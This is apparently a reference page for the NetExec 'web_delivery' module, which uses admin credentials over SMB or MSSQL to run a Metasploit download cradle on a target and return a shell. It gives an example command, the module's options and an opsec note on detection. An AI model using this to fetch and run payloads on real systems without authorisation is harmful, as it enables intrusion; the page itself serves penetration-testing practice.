# web_delivery

`Admin-tier` · protocols: `smb`, `mssql` · category: Privilege Escalation

Kicks off a Metasploit Payload using the exploit/multi/script/web_delivery module

- **Phase:** `execution`
- **Requires:** admin-cred, metasploit-handler
- **Produces:** shell

## Opsec

Downloads and runs a Metasploit web_delivery payload; staged payload traffic is a common detection point.

## Notes

One-liner style Metasploit shell delivery through nxc's exec mechanism.

## Module options

```text
URL  URL for the download cradle
PAYLOAD  Payload architecture (choices: 64 or 32) Default: 64
```

## Example

```bash
nxc smb <target> -u user -p pass -M web_delivery
```

Source: `nxc/modules/web_delivery.py` (42 lines)